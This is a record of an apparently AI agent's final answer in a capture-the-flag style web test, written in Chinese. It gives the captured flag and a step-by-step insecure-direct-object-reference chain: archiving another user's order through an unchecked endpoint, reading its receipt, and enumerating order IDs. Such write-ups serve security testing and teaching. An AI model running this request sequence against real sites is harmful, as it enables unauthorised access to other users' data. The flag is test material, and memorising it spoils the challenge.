# Action Call Record

## Action

- Name: directly_answer
- Human Readable Thought: 

## Params

```json
{"@action":"directly_answer","answer_payload":"## 结果\n\n**flag{8b9df79e-91eb-4f4e-8449-5e1d207a0d83}**\n\n## 利用链\n\n| 步骤 | 请求 | 观测 |\n|---|---|---|\n| 1 | `POST /` `username=test` | 302 → `/password/test`，页面隐藏字段 `user_id=10032`，Welcome John |\n| 2 | `POST /password/test` `username=test\u0026user_id=10032\u0026password=test` | 302 → `/dashboard`，`Set-Cookie: session={\"user_id\":10032}` |\n| 3 | `GET /order/300198/receipt`（未归档） | 401 `The order does not exist, or you are not the creator nor the archiver` |\n| 4 | `GET /order/300198/archive`（他人订单） | 200，订单被归档，响应为自身 `/orders` 列表（订单从原主人列表消失） |\n| 5 | `GET /order/300198/receipt` | 200，回单正文即 flag |\n\n## 漏洞根因\n\n- `GET /order/\u003corder_id\u003e/archive` 只校验订单是否存在（不存在 404），**不校验归属**，并把当前会话用户写入 `archiver` 字段。\n- `GET /order/\u003corder_id\u003e/receipt` 的授权条件为 `creator` 或 `archiver`，而 `archiver` 可被任意登录用户通过上一步写入，形成越权读取他人订单回单。\n- 订单 ID 用 `{{int(300061-300500)}}` 批量枚举，以 archive 的 404/200 差异作为存在性判定，命中他人订单 `300198`（其余 300123/300214/300327/300481 属测试账号 test）。\n\n## 其他观测\n\n- 对 `/password/test` 提交 `user_id=10033`，服务端仍下发 `{\"user_id\":10032}`，隐藏字段未被信任，此分支不成立。\n- 用户名枚举（admin/administrator/john/…）均返回 `User not found`，仅 `test` 存在。\n\n已将该越权风险（HIGH，unauth-access）写入风险库，并保存完整证据与请求/响应报文。","identifier":"deliver_flag_and_chain"}
```

